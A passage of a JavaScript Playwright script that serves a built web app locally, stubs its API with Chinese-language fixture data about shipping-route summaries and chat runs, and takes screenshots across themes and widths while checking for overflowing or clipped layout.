const CSP = "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; connect-src 'self'; frame-ancestors 'none'; base-uri 'none'; form-action 'self'";
const server = createServer((req, res) => {
  let file = resolve(dist, `.${new URL(req.url, 'http://x').pathname}`);
  if (!file.startsWith(dist + sep) || !existsSync(file) || !extname(file)) file = join(dist, 'index.html');
  res.writeHead(200, { 'Content-Type': TYPES[extname(file)] ?? 'application/octet-stream', 'Content-Security-Policy': CSP });
  res.end(readFileSync(file));
});
await new Promise((ok) => server.listen(Number(flag('--port') ?? 0), '127.0.0.1', ok));
const base = `http://127.0.0.1:${server.address().port}`;

// ------------------------------------------------------------------------------------------------ the API
const AT = '2026-12-22T03:47:14Z';
const SUMMARY = '# 本周概况\n\n三条航线里 **宁波 → 长滩** 毛利最低 [1]。\n\n- 滞期费偏高\n- 建议重新询价\n\n---\n\n## 下一步\n\n等待负责人确认。';
async function stub(page, c) {
  let read = 0;
  await page.route(/\/(v1|api)\/|shell-config\.json/, async (route) => {
    const path = new URL(route.request().url()).pathname;
    const json = (body, status = 200) => route.fulfill({ status, contentType: 'application/json', body: JSON.stringify(body) });
    if (path === '/shell-config.json') return json({ devMode: true, version: 'gallery' });
    if (path === '/v1/me') return json({ subject: 'dave', roles: [], memory: false, knowledge: true, connections: true });
    if (path === '/v1/workspaces') return json({ workspaces: [{ workspaceId: 'w1', name: 'ops', displayName: '运营' }] });
    if (path === '/v1/workspaces/ops') return json({ workspace: { workspaceId: 'w1', name: 'ops', displayName: '运营' }, roles: [], member: true });
    if (path.endsWith('/apps')) return json({ apps: [{ installation: { installationId: 'x', app: 'profit', version: '1.0.0' }, digest: 'd', manifest: { name: 'profit', version: '1.0.0', title: '航线助手', publisher: 'p', capabilities: [], actions: [
      { name: 'ask', title: '提问', target: { kind: 'host.run', agent: 'route-assistant' }, input: { type: 'object', required: ['message'], properties: { message: { type: 'string' }, files: { type: 'array', items: { type: 'string', format: 'idp-file' } } }, additionalProperties: false } }] } }] });
    if (path.endsWith('/inbox/stream')) return route.fulfill({ status: 200, contentType: 'text/event-stream', body: '' });
    if (path.endsWith('/inbox')) return json({ items: c.inbox ? [{ itemId: 'i1', workspaceId: 'w1', producer: 'host', externalRef: 'e', kind: 'run', title: '航线周报', summary: SUMMARY, ref: { system: 'host', kind: 'run', id: 'ws_1' }, priority: 'normal', actions: [], entities: [], status: 'open', sources: SOURCES.slice(0, 1), version: 1, createdAt: AT, updatedAt: AT }] : [] });
    if (path.endsWith('/conversations')) return json({ conversations: c.fresh ? [] : [{ threadId: 'thr_1', app: 'profit', action: 'ask', agent: 'route-assistant', runs: 1, firstAt: AT, lastAt: AT, lastRunId: 'ws_1' }] });
    if (path.endsWith('/connections')) return json({ connections: [{ id: 'github', title: 'GitHub', status: 'not_connected' }] });
    if (path.endsWith('/threads/thr_1/messages')) return json({ messages: c.messages.map((m, i) => ({ id: `m_${i}`, ...m })) });
    if (path.endsWith('/threads/thr_1/runs')) return json({ runs: c.runs.map((r, i) => ({ runId: `ws_${i + 1}`, threadId: 'thr_1', createdAt: AT.replace('47', String(47 + i)), ...(r.status === 'RUNNING' ? {} : { finishedAt: AT }), ...r })) });
    if (/\/runs\/ws_\d\/events$/.test(path)) {
      // the first reading gives the events; a run that goes on is asked for again after a moment, and has nothing new
      const events = read++ ? [] : c.live ?? [];
      return route.fulfill({ status: 200, contentType: 'text/event-stream', body: events.map((e, i) => `id: ${i + 1}\ndata: ${JSON.stringify(e)}\n\n`).join('') });
    }
    if (path.endsWith('/surface')) return route.fulfill({ status: 204 }); // never refreshed
    if (path.endsWith('/answer')) return json({ error: { code: 'TARGET_UNAVAILABLE', message: 'x' } }, 502);
    if (path.endsWith('/surface/refresh')) return json({ error: { code: 'surface.fetch_failed', message: 'x' } }, 502);
    if (path.endsWith('/files')) return json({ files: [] });
    if (route.request().method() === 'POST' && /report/.test(path)) return json({});
    if (path.startsWith('/v1/knowledge')) return json({ bases: [], knowledgeBases: [] });
    return json({ error: { code: 'NOT_FOUND', message: path } }, 404);
  });
}

const browser = await chromium.launch({ executablePath: executable(), args: ['--no-sandbox', '--host-resolver-rules=MAP * ~NOTFOUND , EXCLUDE 127.0.0.1'] });
const problems = [];
let shots = 0;
try {
  for (const [name, c] of Object.entries(CASES)) {
    if (only && !only.includes(name)) continue;
    for (const theme of themes) {
      for (const width of widths) {
        const at = `${name} ${theme} ${width}`;
        const context = await browser.newContext({ viewport: { width, height: 900 }, locale: 'zh-CN', timezoneId: 'Asia/Shanghai', reducedMotion: 'reduce' });
        const page = await context.newPage();
        page.on('console', (m) => { if (m.type() === 'error' && !c.refusal) problems.push(`${at}: ${m.text()}`); });
        await page.addInitScript((t) => { sessionStorage.setItem('idp-workspace.token', 'gallery'); localStorage.setItem('idp-workspace.theme', t); }, theme);
        await stub(page, c);
        await page.goto(base);
        if (c.inbox) await page.locator('.item .md').waitFor();
        else {
          await page.getByRole('button', { name: '对话', exact: true }).click();
          if (c.fresh) await page.locator('.chat-welcome').waitFor();
          else {
            if (width < 900) await page.locator('.side-toggle').first().click();
            await page.locator('.chat-item').first().click();
            await page.locator('.turn.assistant').nth(c.runs.length - 1).waitFor();
            if (c.live) await page.locator('.turn.assistant .answer > :nth-child(2), .thinking').first().waitFor();
            if (c.card) await page.getByTestId(c.card).last().waitFor(); // its code comes when it is first shown
          }
          if (c.shown) await page.getByRole('status').filter({ hasText: '界面已显示' }).waitFor({ state: 'attached', timeout: 15000 });
          await c.act?.(page);
          // the conversation scrolls inside itself: give the window the height of what is in it, so that one picture holds it all
          const need = await page.evaluate(() => { const l = document.querySelector('.transcript'); return innerHeight + l.scrollHeight - l.clientHeight; });
          if (need > 900) await page.setViewportSize({ width, height: Math.min(need + 40, 16000) });
          const wide = await page.evaluate(() => { const l = document.querySelector('.transcript'); return l.scrollWidth - l.clientWidth; });
          if (wide > 0) problems.push(`${at}: the conversation scrolls sideways by ${wide} px`);
          // D106, D113, D126: every line of an address, a form or a question that waits for the member lies inside everything around it: nothing cuts it, nothing has it scroll
          const cut = await page.evaluate(() => [...document.querySelectorAll(':is(.browse, .ask) bdi:not(details:not([open]) *)')].filter((b) => {
            for (let e = b.parentElement; !e.matches('.transcript'); e = e.parentElement) {
              const box = e.getBoundingClientRect();
              if ([...b.getClientRects()].some((r) => r.left < box.left - 1 || r.right > box.right + 1 || r.top < box.top - 1 || r.bottom > box.bottom + 1)) return true;
            }
            return false;
          }).length);
          if (cut > 0) problems.push(`${at}: ${cut} parts of what is asked reach out of the card`);
        }
        await page.mouse.move(0, 0);
        await page.waitForTimeout(150);
        await page.screenshot({ path: join(out, `${name}-${theme}-${width}.png`) });
        shots++;
        await context.close();
      }
    }
  }
} finally {
  await browser.close();
  server.closeAllConnections();
  server.close();
  rmSync(dist, { recursive: true, force: true });
}
for (const p of [...new Set(problems)]) console.log(p);
console.log(`${shots} pictures in ${out}`);
